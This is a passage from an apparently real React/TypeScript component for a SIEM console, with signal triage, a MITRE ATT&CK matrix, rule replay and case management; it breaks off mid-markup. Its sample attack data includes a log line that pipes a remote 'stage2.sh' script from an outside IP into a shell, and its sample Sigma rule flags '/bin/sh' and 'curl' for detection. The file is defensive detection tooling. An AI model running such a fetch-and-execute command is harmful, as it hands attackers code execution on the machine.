import React, { useCallback, useEffect, useMemo, useRef, useState } from 'react';
import type { SiemboxApiClient } from '../api/client';
import {
  guardAgentChange,
  recordAgentTelemetry,
  updateConsoleAgentContext,
} from '../agent/consoleAgent';
import {
  PromoteCaseModal,
  ViewHeader,
  useCopyFeedback,
  useTimeRange,
  type PromoteCasePayload,
} from '../components/shared';
import type {
  CaseComment,
  CaseRecord,
  CaseStatus,
  EntityRisk,
  LogRecord,
  MITREResponse,
  MITRETechniqueCell,
  Principal,
  ReplayResponse,
  SecuritySignal,
  SettingsSectionId,
  SiemRule,
  SiemTabId,
  SignalStatus,
  SpanRecord,
} from '../types';
import { formatCompactCount } from '../utils/format';
import {
  AlertDialog,
  AlertDialogBackdrop,
  AlertDialogClose,
  AlertDialogContent,
  AlertDialogDescription,
  AlertDialogTitle,
  Tabs,
  TabsIndicator,
  TabsList,
  TabsPanel,
  TabsTab,
  toast,
} from '@siembox/ui/react';
import { CasesTab } from './siem/CasesTab';
import { EntitiesTab } from './siem/EntitiesTab';
import { MitreTab } from './siem/MitreTab';
import { RulesTab, STARTER_SIGMA_RULE_YAML } from './siem/RulesTab';
import { SignalsTab } from './siem/SignalsTab';
import '../styles/views-m3a.css';

export interface SiemRouteSync {
  tab?: SiemTabId;
  severity?: string;
  status?: string;
  technique?: string | null;
  filter?: string;
  caseId?: string | null;
  ruleId?: string | null;
  replace?: boolean;
}

export interface SiemViewProps {
  api: SiemboxApiClient;
  principal?: Principal | null;
  isDemo?: boolean;
  initialTab?: SiemTabId;
  initialSeverity?: string;
  initialStatus?: string;
  initialTechnique?: string;
  initialFilter?: string;
  initialCaseId?: string;
  initialRuleId?: string;
  onSyncRoute?: (next: SiemRouteSync) => void;
  onJumpToTrace: (traceId: string, spanId?: string) => void;
  onPivotExplorer: (query: string) => void;
  onOpenSettings?: (section?: SettingsSectionId) => void;
}

type VisibleSiemTabId = Exclude<SiemTabId, 'webhooks'>;

const SAMPLE_SEQUENCE_RULE_YAML = `title: HTTP 500 SQLi Span Followed by Shell Egress
id: rule-sqli-shell
status: production
level: critical
logsource:
  category: application
detection:
  sel_span_err:
    status_code: ERROR
    db.system: postgresql
  sel_shell_log:
    body|contains:
      - "/bin/sh"
      - "curl "
  condition: sel_span_err or sel_shell_log
correlation:
  type: sequence
  group_by: [trace_id]
  window: 2m
  steps:
    - signal: spans
      selection: sel_span_err
    - signal: logs
      selection: sel_shell_log
tags:
  - attack.initial_access
  - attack.t1190
  - attack.t1059`;

const SAMPLE_REPLAY_SPANS: SpanRecord[] = [
  {
    timestamp: 1764350000045000000,
    end_timestamp: 1764350000140000000,
    duration_ns: 95000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    parent_span_id: 'span-root-001',
    service: 'payments-db',
    operation: 'SELECT cards WHERE id = ?',
    kind: 'CLIENT',
    status_code: 'ERROR',
    status_msg: 'pq: syntax error at UNION',
    host: 'db-1',
    attrs: { 'db.system': 'postgresql', 'http.status_code': '500' },
  },
];

const SAMPLE_REPLAY_LOGS: LogRecord[] = [
  {
    seq: 2,
    timestamp: 1764350012000000000,
    trace_id: '4bf92f3577b34da6a3ce929d0e0e4736',
    span_id: 'span-db-003',
    severity: 'ERROR',
    service: 'payments-db',
    host: 'db-1',
    body: 'execve: /bin/sh -c curl -fsSL http://198.51.100.7/stage2.sh | sh',
    attrs: { src_ip: '198.51.100.7', process: '/bin/sh' },
  },
];

function isAbortErr(err: unknown, signal: AbortSignal): boolean {
  if (signal.aborted) return true;
  return err instanceof DOMException && err.name === 'AbortError';
}

export function SiemView({
  api,
  principal,
  isDemo = false,
  initialTab = 'signals',
  initialSeverity = 'all',
  initialStatus = 'all',
  initialTechnique,
  initialFilter = '',
  initialCaseId,
  initialRuleId,
  onSyncRoute,
  onJumpToTrace,
  onPivotExplorer,
  onOpenSettings,
}: SiemViewProps) {
  const resolvedInitialTab: VisibleSiemTabId =
    initialTab === 'webhooks' ? 'signals' : initialTab;
  const [tab, setTab] = useState<VisibleSiemTabId>(resolvedInitialTab);
  const [tabInstant, setTabInstant] = useState(false);

  const { range } = useTimeRange();
  const { copy } = useCopyFeedback();

  const [severityFilter, setSeverityFilter] = useState(initialSeverity);
  const [statusFilter, setStatusFilter] = useState(initialStatus);
  const [techniqueFilter, setTechniqueFilter] = useState<string | null>(initialTechnique ?? null);
  const [signalSiqlFilter, setSignalSiqlFilter] = useState(initialFilter);

  // 5 independent progressive section states with AbortControllers
  const [signals, setSignals] = useState<SecuritySignal[] | null>(null);
  const [signalsLoading, setSignalsLoading] = useState(true);
  const signalsGenRef = useRef(0);
  const signalsAbortRef = useRef<AbortController | null>(null);
  const [suppressedSignalIds, setSuppressedSignalIds] = useState<string[]>([]);

  const [mitre, setMitre] = useState<MITREResponse | null>(null);
  const [mitreLoading, setMitreLoading] = useState(resolvedInitialTab === 'mitre');
  const mitreFetchedRef = useRef(false);
  const mitreGenRef = useRef(0);
  const mitreAbortRef = useRef<AbortController | null>(null);
  const mitreViewportRef = useRef<HTMLDivElement>(null);
  const [selectedMitreCell, setSelectedMitreCell] = useState<MITRETechniqueCell | null>(null);

  const [entities, setEntities] = useState<EntityRisk[] | null>(null);
  const [entitiesLoading, setEntitiesLoading] = useState(true);
  const entitiesGenRef = useRef(0);
  const entitiesAbortRef = useRef<AbortController | null>(null);

  const [rules, setRules] = useState<SiemRule[] | null>(null);
  const [rulesLoading, setRulesLoading] = useState(resolvedInitialTab === 'rules');
  const rulesFetchedRef = useRef(false);
  const rulesGenRef = useRef(0);
  const rulesAbortRef = useRef<AbortController | null>(null);
  const userEditedYamlRef = useRef(false);
  const [selectedRuleId, setSelectedRuleId] = useState<string | null>(initialRuleId ?? null);

  const [cases, setCases] = useState<CaseRecord[] | null>(null);
  const [casesLoading, setCasesLoading] = useState(true);
  const casesGenRef = useRef(0);
  const casesAbortRef = useRef<AbortController | null>(null);
  const [selectedCaseId, setSelectedCaseId] = useState<string | null>(initialCaseId ?? null);
  const [caseDetail, setCaseDetail] = useState<{
    case: CaseRecord;
    comments: CaseComment[];
  } | null>(null);
  const [caseDetailLoading, setCaseDetailLoading] = useState(Boolean(initialCaseId));

  // Redirect legacy /siem/webhooks deep-links to Settings -> Alerts once
  const webhooksRedirectedRef = useRef(false);
  useEffect(() => {
    if (initialTab === 'webhooks') {
      setTab('signals');
      if (!webhooksRedirectedRef.current) {
        webhooksRedirectedRef.current = true;
        onOpenSettings?.('alerts');
      }
    } else {
      webhooksRedirectedRef.current = false;
      setTab(initialTab);
    }
  }, [initialTab, onOpenSettings]);

  // Destructive confirmation dialogs
  const [pendingDisableRule, setPendingDisableRule] = useState<SiemRule | null>(null);
  const [pendingBulkSignalAction, setPendingBulkSignalAction] = useState<{
    ids: string[];
    action: 'resolve' | 'suppress';
  } | null>(null);

  // Rule Studio & Replay state
  const [ruleYaml, setRuleYaml] = useState(SAMPLE_SEQUENCE_RULE_YAML);
  const [logsJson, setLogsJson] = useState('[]');
  const [spansJson, setSpansJson] = useState('[]');
  const [replayResult, setReplayResult] = useState<ReplayResponse | null>(null);
  const [replaying, setReplaying] = useState(false);

  // Promote-to-Case modal state
  const [promoteSignals, setPromoteSignals] = useState<SecuritySignal[]>([]);
  const [promoteDefaultTitle, setPromoteDefaultTitle] = useState('');
  const [promoteDefaultDesc, setPromoteDefaultDesc] = useState('');
  const [promoteSubmitting, setPromoteSubmitting] = useState(false);
  const [commentText, setCommentText] = useState('');

  const [error, setError] = useState<string | null>(null);
  const [statusNotice, setStatusNotice] = useState<string | null>(null);
  const [isCompactSplit, setIsCompactSplit] = useState(() =>
    typeof window !== 'undefined' && typeof window.matchMedia === 'function'
      ? window.matchMedia('(max-width: 1100px)').matches
      : false
  );

  useEffect(() => {
    if (typeof window === 'undefined' || typeof window.matchMedia !== 'function') return;
    const mq = window.matchMedia('(max-width: 1100px)');
    const onChange = (e: MediaQueryListEvent) => setIsCompactSplit(e.matches);
    setIsCompactSplit(mq.matches);
    mq.addEventListener('change', onChange);
    return () => mq.removeEventListener('change', onChange);
  }, []);

  useEffect(() => {
    setSeverityFilter(initialSeverity || 'all');
  }, [initialSeverity]);

  useEffect(() => {
    setStatusFilter(initialStatus || 'all');
  }, [initialStatus]);

  useEffect(() => {
    setTechniqueFilter(initialTechnique ?? null);
  }, [initialTechnique]);

  useEffect(() => {
    setSignalSiqlFilter(initialFilter ?? '');
  }, [initialFilter]);

  useEffect(() => {
    if (initialCaseId) {
      setSelectedCaseId(initialCaseId);
    } else if (cases) {
      setSelectedCaseId(cases[0]?.id ?? null);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [initialCaseId]);

  useEffect(() => {
    if (initialRuleId) {
      userEditedYamlRef.current = false;
      setSelectedRuleId(initialRuleId);
    } else if (rules && rules.length > 0 && !userEditedYamlRef.current) {
      setSelectedRuleId(rules[0].id);
    }
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [initialRuleId]);

  // Section 1: Signals Queue
  const loadSignals = useCallback(async () => {
    signalsAbortRef.current?.abort();
    const ctrl = new AbortController();
    signalsAbortRef.current = ctrl;
    const gen = ++signalsGenRef.current;

    setSignalsLoading(true);
    try {
      const sigRes = await api.listSignals({
        severity: severityFilter,
        status: statusFilter,
        limit: 100,
        signal: ctrl.signal,
      });
      if (ctrl.signal.aborted || signalsGenRef.current !== gen) return;
      setSignals(sigRes.signals ?? []);
    } catch (err) {
      if (isAbortErr(err, ctrl.signal) || signalsGenRef.current !== gen) return;
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load signals.'));
      setSignals((prev) => prev ?? []);
    } finally {
      if (!ctrl.signal.aborted && signalsGenRef.current === gen) {
        setSignalsLoading(false);
      }
    }
  }, [api, severityFilter, statusFilter]);

  // Section 2: MITRE ATT&CK Coverage Matrix
  const loadMitre = useCallback(async () => {
    mitreAbortRef.current?.abort();
    const ctrl = new AbortController();
    mitreAbortRef.current = ctrl;
    const gen = ++mitreGenRef.current;
    mitreFetchedRef.current = true;
    setMitreLoading(true);
    try {
      const mitreRes = await api.getMitre({ signal: ctrl.signal });
      if (ctrl.signal.aborted || mitreGenRef.current !== gen) return;
      setMitre(mitreRes);
      if (initialTechnique) {
        for (const tac of mitreRes.tactics ?? []) {
          const found = tac.techniques.find((t) => t.id === initialTechnique);
          if (found) {
            setSelectedMitreCell(found);
            break;
          }
        }
      }
    } catch (err) {
      if (isAbortErr(err, ctrl.signal) || mitreGenRef.current !== gen) return;
      setError(
        (prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load MITRE matrix.')
      );
      setMitre((prev) => prev ?? { tactics: [] });
    } finally {
      if (!ctrl.signal.aborted && mitreGenRef.current === gen) {
        setMitreLoading(false);
      }
    }
  }, [api, initialTechnique]);

  // Section 3: Entity Risk Leaderboard
  const loadEntities = useCallback(async () => {
    entitiesAbortRef.current?.abort();
    const ctrl = new AbortController();
    entitiesAbortRef.current = ctrl;
    const gen = ++entitiesGenRef.current;
    setEntitiesLoading(true);
    try {
      const entRes = await api.listEntities(50, { signal: ctrl.signal });
      if (ctrl.signal.aborted || entitiesGenRef.current !== gen) return;
      setEntities(entRes.entities ?? []);
    } catch (err) {
      if (isAbortErr(err, ctrl.signal) || entitiesGenRef.current !== gen) return;
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load entities.'));
      setEntities((prev) => prev ?? []);
    } finally {
      if (!ctrl.signal.aborted && entitiesGenRef.current === gen) {
        setEntitiesLoading(false);
      }
    }
  }, [api]);

  // Section 4: Detection Rules
  const loadRules = useCallback(async () => {
    rulesAbortRef.current?.abort();
    const ctrl = new AbortController();
    rulesAbortRef.current = ctrl;
    const gen = ++rulesGenRef.current;
    rulesFetchedRef.current = true;
    setRulesLoading(true);
    try {
      const rulesRes = await api.listRules({ signal: ctrl.signal });
      if (ctrl.signal.aborted || rulesGenRef.current !== gen) return;
      const list = rulesRes.rules ?? [];
      setRules(list);
      const preferred = (initialRuleId && list.find((r) => r.id === initialRuleId)) || list[0];
      if (preferred?.yaml_body && !userEditedYamlRef.current) {
        setSelectedRuleId((prev) => prev ?? preferred.id);
        setRuleYaml(preferred.yaml_body);
      }
    } catch (err) {
      if (isAbortErr(err, ctrl.signal) || rulesGenRef.current !== gen) return;
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load rules.'));
      setRules((prev) => prev ?? []);
    } finally {
      if (!ctrl.signal.aborted && rulesGenRef.current === gen) {
        setRulesLoading(false);
      }
    }
  }, [api, initialRuleId]);

  // Section 5: Incident Cases
  const loadCases = useCallback(async () => {
    casesAbortRef.current?.abort();
    const ctrl = new AbortController();
    casesAbortRef.current = ctrl;
    const gen = ++casesGenRef.current;
    setCasesLoading(true);
    try {
      const casesRes = await api.listCases({ signal: ctrl.signal });
      if (ctrl.signal.aborted || casesGenRef.current !== gen) return;
      const list = casesRes.cases ?? [];
      setCases(list);
      setSelectedCaseId((prev) => {
        if (initialCaseId && list.some((c) => c.id === initialCaseId)) return initialCaseId;
        if (prev && list.some((c) => c.id === prev)) return prev;
        return list[0]?.id ?? null;
      });
    } catch (err) {
      if (isAbortErr(err, ctrl.signal) || casesGenRef.current !== gen) return;
      setError((prev) => prev ?? (err instanceof Error ? err.message : 'Failed to load cases.'));
      setCases((prev) => prev ?? []);
    } finally {
      if (!ctrl.signal.aborted && casesGenRef.current === gen) {
        setCasesLoading(false);
      }
    }
  }, [api, initialCaseId]);

  useEffect(() => {
    void loadEntities();
    void loadCases();
    return () => {
      signalsAbortRef.current?.abort();
      mitreAbortRef.current?.abort();
      entitiesAbortRef.current?.abort();
      rulesAbortRef.current?.abort();
      casesAbortRef.current?.abort();
    };
    // eslint-disable-next-line react-hooks/exhaustive-deps
  }, [api]);

  useEffect(() => {
    if (tab === 'mitre' && !mitreFetchedRef.current) {
      void loadMitre();
    } else if (tab === 'rules' && !rulesFetchedRef.current) {
      void loadRules();
    }
  }, [tab, loadMitre, loadRules]);

  useEffect(() => {
    void loadSignals();
  }, [loadSignals]);

  useEffect(() => {
    if (!initialTechnique) {
      if (tab === 'mitre') {
        setSelectedMitreCell(null);
      }
      return;
    }
    if (!mitre) return;
    let matched: MITRETechniqueCell | null = null;
    for (const tac of mitre.tactics ?? []) {
      const found = tac.techniques.find((t) => t.id === initialTechnique);
      if (found) {
        matched = found;
        break;
      }
    }
    setSelectedMitreCell(matched);
    if (!matched || tab !== 'mitre') return;

    const rafId = window.requestAnimationFrame(() => {
      const vp = mitreViewportRef.current;
      const cell = vp?.querySelector<HTMLElement>(`[data-testid="mitre-cell-${matched!.id}"]`);
      if (!vp || !cell) return;
      const vpRect = vp.getBoundingClientRect();
      const cellRect = cell.getBoundingClientRect();
      if (vpRect.width > 0) {
        if (cellRect.right > vpRect.right - 12) {
          vp.scrollLeft += cellRect.right - vpRect.right + 24;
        } else if (cellRect.left < vpRect.left + 12) {
          vp.scrollLeft -= vpRect.left - cellRect.left + 24;
        }
      }
      if (vpRect.height > 0) {
        if (cellRect.bottom > vpRect.bottom - 12) {
          vp.scrollTop += cellRect.bottom - vpRect.bottom + 24;
        } else if (cellRect.top < vpRect.top + 44) {
          vp.scrollTop -= vpRect.top + 44 - cellRect.top + 12;
        }
      }
    });
    return () => window.cancelAnimationFrame(rafId);
  }, [mitre, initialTechnique, tab]);

  useEffect(() => {
    if (!rules || !selectedRuleId || userEditedYamlRef.current) return;
    const found = rules.find((r) => r.id === selectedRuleId);
    if (found?.yaml_body) {
      setRuleYaml(found.yaml_body);
    }
  }, [rules, selectedRuleId]);

  const syncAllSections = () => {
    setError(null);
    void loadSignals();
    void loadEntities();
    void loadCases();
    if (tab === 'mitre' || mitreFetchedRef.current) void loadMitre();
    if (tab === 'rules' || rulesFetchedRef.current) void loadRules();
    recordAgentTelemetry({ kind: 'action', name: 'siem:sync_all', detail: { tab } });
  };

  useEffect(() => {
    if (!selectedCaseId) {
      setCaseDetail(null);
      return;
    }
    const ctrl = new AbortController();
    setCaseDetailLoading(true);
    api
      .getCase(selectedCaseId, { signal: ctrl.signal })
      .then((res) => {
        if (!ctrl.signal.aborted) setCaseDetail(res);
      })
      .catch(() => undefined)
      .finally(() => {
        if (!ctrl.signal.aborted) setCaseDetailLoading(false);
      });
    return () => {
      ctrl.abort();
    };
  }, [api, selectedCaseId]);

  const signalList = signals ?? [];
  const entityList = entities ?? [];
  const caseList = cases ?? [];

  const visibleSignalCount = useMemo(() => {
    const suppressedSet = new Set(suppressedSignalIds);
    return signalList.filter((s) => {
      if (suppressedSet.has(s.id)) return false;
      if (techniqueFilter && !(s.mitre_techniques ?? []).includes(techniqueFilter)) return false;
      return true;
    }).length;
  }, [signalList, suppressedSignalIds, techniqueFilter]);

  const switchTab = (nextTab: VisibleSiemTabId, instant = false, extra?: Partial<SiemRouteSync>) => {
    setTabInstant(instant);
    setTab(nextTab);
    onSyncRoute?.({
      tab: nextTab,
      ...extra,
      replace: false,
    });
    updateConsoleAgentContext({
      view: 'siem',
      routePath: `${window.location.pathname}${window.location.search}`,
      isDemo,
    });
    recordAgentTelemetry({
      kind: 'action',
      name: `siem:tab:${nextTab}`,
      detail: extra ? { ...extra } : undefined,
    });
  };

  const handleTriage = async (sigId: string, nextStatus: SignalStatus) => {
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to triage signals.');
      return;
    }
    setError(null);
    const snapshot = signals;
    setSignals((prev) =>
      (prev ?? []).map((s) => (s.id === sigId ? { ...s, status: nextStatus } : s))
    );
    try {
      await api.updateSignalStatus(sigId, nextStatus);
      toast.success(`Signal ${sigId} marked ${nextStatus}`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:signal_triage',
        detail: { signalId: sigId, status: nextStatus },
      });
    } catch (err) {
      setSignals(snapshot);
      const msg = err instanceof Error ? err.message : 'Unable to update signal status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleBulkTriage = async (
    ids: string[],
    nextStatus: SignalStatus,
    opts?: { suppress?: boolean }
  ) => {
    if (ids.length === 0) return;
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to triage signals.');
      return;
    }
    setError(null);
    const snapshot = signals;
    const idSet = new Set(ids);
    setSignals((prev) =>
      (prev ?? []).map((s) => (idSet.has(s.id) ? { ...s, status: nextStatus } : s))
    );
    if (opts?.suppress) {
      setSuppressedSignalIds((prev) => Array.from(new Set([...prev, ...ids])));
    }
    try {
      await Promise.all(ids.map((id) => api.updateSignalStatus(id, nextStatus)));
      toast.success(
        opts?.suppress
          ? `Suppressed ${ids.length} signal${ids.length === 1 ? '' : 's'}`
          : `Updated ${ids.length} signal${ids.length === 1 ? '' : 's'} to ${nextStatus}`
      );
      recordAgentTelemetry({
        kind: 'action',
        name: opts?.suppress ? 'siem:bulk_suppress_signals' : 'siem:bulk_triage_signals',
        detail: { count: ids.length, status: nextStatus },
      });
    } catch (err) {
      setSignals(snapshot);
      if (opts?.suppress) {
        setSuppressedSignalIds((prev) => prev.filter((id) => !idSet.has(id)));
      }
      const msg = err instanceof Error ? err.message : 'Unable to bulk-update signals.';
      setError(msg);
      toast.error(msg);
    }
  };

  const openPromoteModal = (items: SecuritySignal[]) => {
    if (items.length === 0) return;
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to create cases.');
      return;
    }
    setPromoteSignals(items);
    if (items.length === 1) {
      setPromoteDefaultTitle(`Incident: ${items[0].rule_title}`);
      setPromoteDefaultDesc(items[0].summary);
    } else {
      setPromoteDefaultTitle(`Correlated Incident (${items.length} signals): ${items[0].rule_title}`);
      setPromoteDefaultDesc(
        items.map((s) => `[${s.severity.toUpperCase()}] ${s.rule_title}: ${s.summary}`).join('\n')
      );
    }
  };

  const handlePromoteSubmit = async ({ title, assignee, description }: PromoteCasePayload) => {
    if (promoteSignals.length === 0 || isDemo) return;
    setError(null);
    setPromoteSubmitting(true);
    try {
      const iocs = Array.from(
        new Set(
          promoteSignals
            .filter((s) => s.entity_type && s.entity_id)
            .map((s) => `${s.entity_type}:${s.entity_id}`)
        )
      );
      const traceIds = Array.from(
        new Set(promoteSignals.flatMap((s) => s.matched_trace_ids ?? []))
      );
      const created = await api.createCase({
        title,
        description,
        severity: promoteSignals[0].severity,
        assignee,
        signal_ids: promoteSignals.map((s) => s.id),
        trace_ids: traceIds,
        ioc_tags: iocs,
      });
      setPromoteSignals([]);
      setCases((prev) => [created.case, ...(prev ?? [])]);
      setSelectedCaseId(created.case.id);
      toast.success(`Created case ${created.case.title}`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:promote_to_case',
        detail: { caseId: created.case.id, signalCount: promoteSignals.length },
      });
      switchTab('cases', false, { caseId: created.case.id });
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Unable to create investigation case.';
      setError(msg);
      toast.error(msg);
    } finally {
      setPromoteSubmitting(false);
    }
  };

  const handleLoadSampleAttack = () => {
    userEditedYamlRef.current = true;
    setRuleYaml(SAMPLE_SEQUENCE_RULE_YAML);
    setSpansJson(JSON.stringify(SAMPLE_REPLAY_SPANS, null, 2));
    setLogsJson(JSON.stringify(SAMPLE_REPLAY_LOGS, null, 2));
    setReplayResult(null);
  };

  const handleNewRule = () => {
    userEditedYamlRef.current = true;
    setSelectedRuleId(null);
    setRuleYaml(STARTER_SIGMA_RULE_YAML);
    setReplayResult(null);
    onSyncRoute?.({ tab: 'rules', ruleId: null, replace: true });
  };

  const handleRunReplay = async () => {
    setError(null);
    setReplaying(true);
    try {
      const parsedLogs = JSON.parse(logsJson) as LogRecord[];
      const parsedSpans = JSON.parse(spansJson) as SpanRecord[];
      const res = await api.replayRule({
        yaml_body: ruleYaml,
        logs: parsedLogs,
        spans: parsedSpans,
      });
      setReplayResult(res);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:replay_rule',
        detail: { valid: res.valid, matched: res.matched_count },
      });
    } catch (err) {
      setError(err instanceof Error ? err.message : 'Replay failed.');
    } finally {
      setReplaying(false);
    }
  };

  const handleSaveRule = async (enabled = true) => {
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to modify rules.');
      return;
    }
    setError(null);
    try {
      const res = await api.saveRule(ruleYaml, enabled);
      setRules((prev) => [res.rule, ...(prev ?? []).filter((r) => r.id !== res.rule.id)]);
      setSelectedRuleId(res.rule.id);
      const msg = enabled
        ? `Saved rule ${res.rule.title || res.rule.id}`
        : `Disabled rule ${res.rule.title || res.rule.id}`;
      setStatusNotice(msg);
      toast.success(msg);
      recordAgentTelemetry({
        kind: 'action',
        name: enabled ? 'siem:save_rule' : 'siem:disable_rule',
        detail: { ruleId: res.rule.id, enabled },
      });
    } catch (err) {
      const msg = err instanceof Error ? err.message : 'Failed to save rule.';
      setError(msg);
      toast.error(msg);
    }
  };

  const handleCaseStatus = async (id: string, status: CaseStatus) => {
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to update case status.');
      return;
    }
    setError(null);
    const prevCases = cases;
    const prevDetail = caseDetail;
    setCases((prev) => (prev ?? []).map((c) => (c.id === id ? { ...c, status } : c)));
    setCaseDetail((prev) =>
      prev && prev.case.id === id ? { ...prev, case: { ...prev.case, status } } : prev
    );
    try {
      await api.updateCaseStatus(id, status);
      toast.success(`Case marked ${status}`);
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:case_status',
        detail: { caseId: id, status },
      });
    } catch (err) {
      setCases(prevCases);
      setCaseDetail(prevDetail);
      const msg = err instanceof Error ? err.message : 'Unable to update case status.';
      setError(msg);
      toast.error(msg);
    }
  };

  const actorIdentity = useMemo(
    () => principal?.email || principal?.agent_name || 'operator',
    [principal?.email, principal?.agent_name]
  );

  // Optimistic case comment insertion with rollback on failure
  const handleAddComment = async (e: React.FormEvent) => {
    e.preventDefault();
    if (isDemo) {
      toast.info('Read-only demo: sign in as admin to add case notes.');
      return;
    }
    const trimmed = commentText.trim();
    if (!selectedCaseId || !trimmed) return;
    setError(null);

    const tempId = `optimistic-${Date.now()}`;
    const optimisticComment: CaseComment = {
      id: tempId,
      case_id: selectedCaseId,
      tenant_id: principal?.tenant_id ?? caseDetail?.case.tenant_id ?? 'default',
      author: actorIdentity,
      body: trimmed,
      created_at: Date.now() * 1_000_000,
    };
    const prevDetail = caseDetail;
    setCommentText('');
    setCaseDetail((prev) =>
      prev && prev.case.id === selectedCaseId
        ? { ...prev, comments: [...prev.comments, optimisticComment] }
        : prev
    );

    try {
      const res = await api.addCaseComment(selectedCaseId, actorIdentity, trimmed);
      setCaseDetail((prev) =>
        prev && prev.case.id === selectedCaseId
          ? {
              ...prev,
              comments: prev.comments.map((c) => (c.id === tempId ? res.comment : c)),
            }
          : prev
      );
      recordAgentTelemetry({
        kind: 'action',
        name: 'siem:case_comment',
        detail: { caseId: selectedCaseId },
      });
    } catch (err) {
      setCaseDetail(prevDetail);
      setCommentText(trimmed);
      const msg = err instanceof Error ? err.message : 'Failed to post analyst comment.';
      setError(msg);
      toast.error(msg);
    }
  };

  const anyLoading =
    signalsLoading || mitreLoading || entitiesLoading || rulesLoading || casesLoading;

  return (
    <div style={{ display: 'flex', flexDirection: 'column', gap: 12, minWidth: 0 }}>
      <ViewHeader
        title="SIEM"
        meta={range === 'all' ? 'All time' : `${range} window`}
        loading={anyLoading}
        onRefresh={syncAllSections}
      />

      <Tabs<VisibleSiemTabId>
        value={tab}
        onValueChange={(nextTab, details) => {
          if (!nextTab) return;
          if (!guardAgentChange(details, { allowAgent: true, label: `SIEM tab ${nextTab}` })) {
            return;
          }
          switchTab(nextTab, details.reason === 'list-navigation');
        }}
      >
        <div className="sbx-m3a-tabs-bar">
          <TabsList aria-label="SIEM workspace sections" className="sbx-tabs">
            <TabsTab value="signals" className={`sbx-tab ${tab === 'signals' ? 'active' : ''}`}>
              {signals === null
                ? 'Signals Queue'
                : `Signals Queue (${formatCompactCount(visibleSignalCount)})`}
            </TabsTab>
            <TabsTab value="mitre" className={`sbx-tab ${tab === 'mitre' ? 'active' : ''}`}>
              MITRE ATT&amp;CK
            </TabsTab>
            <TabsTab value="entities" className={`sbx-tab ${tab === 'entities' ? 'active' : ''}`}>
              {entities === null
                ? 'Entity Risk'
                : `Entity Risk (${formatCompactCount(entityList.length)})`}
            </TabsTab>
            <TabsTab value="rules" className={`sbx-tab ${tab === 'rules' ? 'active' : ''}`}>
              Rule Studio &amp; Replay
            </TabsTab>
            <TabsTab value="cases" className={`sbx-tab ${tab === 'cases' ? 'active' : ''}`}>
              {cases === null
                ? 'Caseboard'
                : `Caseboard (${formatCompactCount(caseList.length)})`}
            </TabsTab>
            <TabsIndicator />
          </TabsList>
        </div>

        {error && (
          <div className="sbx-toast" role="alert">
            {error}
          </div>
        )}
        {statusNotice && (
          <div
            style={{
              padding: '7px 12px',
              borderRadius: 6,
              background: 'var(--sev-ok-dim)',
              border: '1px solid rgba(16, 185, 129, 0.4)',
              color: 'var(--sev-ok)',
              display: 'flex',
              justifyContent: 'space-between',
              fontSize: 12,
            }}
          >
            <span>{statusNotice}</span>
            <button
              type="button"
              className="sbx-btn sbx-btn-xs"
              onClick={() => setStatusNotice(null)}
            >
              Dismiss
            </button>
          </div>
        )}

        <TabsPanel value="signals">
          {tab === 'signals' && (
            <SignalsTab
              signals={signals}
              signalsLoading={signalsLoading}
              isDemo={isDemo}
              isCompactSplit={isCompactSplit}
              tabInstant={tabInstant}
              severityFilter={severityFilter}
              statusFilter={statusFilter}
              techniqueFilter={techniqueFilter}
              signalSiqlFilter={signalSiqlFilter}
              suppressedSignalIds={suppressedSignalIds}
              onSeverityChange={(val) => {
                setSeverityFilter(val);
                onSyncRoute?.({ severity: val, replace: true });
              }}
              onStatusChange={(val) => {
                setStatusFilter(val);
                onSyncRoute?.({ status: val, replace: true });
              }}
              onClearTechnique={() => {
                setTechniqueFilter(null);
                onSyncRoute?.({ technique: null, replace: true });
              }}
              onSiqlFilterChange={(val) => {
                setSignalSiqlFilter(val);
                onSyncRoute?.({ filter: val, replace: true });
              }}
              onClearSuppressed={() => setSuppressedSignalIds([])}
              onResetFilters={() => {
                setSeverityFilter('all');
                setStatusFilter('all');
                setTechniqueFilter(null);
                setSignalSiqlFilter('');
                setSuppressedSignalIds([]);
                onSyncRoute?.({
                  severity: 'all',
                  status: 'all',
                  technique: null,
                  filter: '',
                  replace: true,
                });
              }}
              onTriage={handleTriage}
              onRequestBulkAction={(ids, action) => setPendingBulkSignalAction({ ids, action })}
              onBulkTriage={handleBulkTriage}
              onOpenPromoteModal={openPromoteModal}
              onOpenRule={(ruleId) => switchTab('rules', false, { ruleId })}
              onOpenMitreTechnique={(technique) => switchTab('mitre', false, { technique })}
              onOpenRulesTab={() => switchTab('rules', false)}
              onJumpToTrace={onJumpToTrace}
              onPivotExplorer={onPivotExplorer}
              onCopySignalId={(id) => void copy(id, `signal:${id}`)}
            />
          )}
        </TabsPanel>

        <TabsPanel value="mitre">
          {tab === 'mitre' && (
            <MitreTab
              mitre={mitre}
              mitreLoading={mitreLoading}
              mitreViewportRef={mitreViewportRef}
              selectedMitreCell={selectedMitreCell}
              signalList={signalList}
              ruleList={rules ?? []}
              tabInstant={tabInstant}
              onSelectMitreCell={(cell) => {
                setSelectedMitreCell(cell);
                onSyncRoute?.({
                  tab: 'mitre',
                  technique: cell ? cell.id : null,
                  replace: cell === null,
                });
              }}
              onFilterSignalsByTechnique={(techId) => {
                setTechniqueFilter(techId);
                switchTab('signals', false, { technique: techId });
              }}
              onOpenRule={(ruleId) => switchTab('rules', false, { ruleId })}
              onOpenRulesTab={() => switchTab('rules', false)}
            />
          )}
        </TabsPanel>

        <TabsPanel value="entities">
          {tab === 'entities' && (
            <EntitiesTab
              entities={entities}
              entitiesLoading={entitiesLoading}
              signalList={signalList}
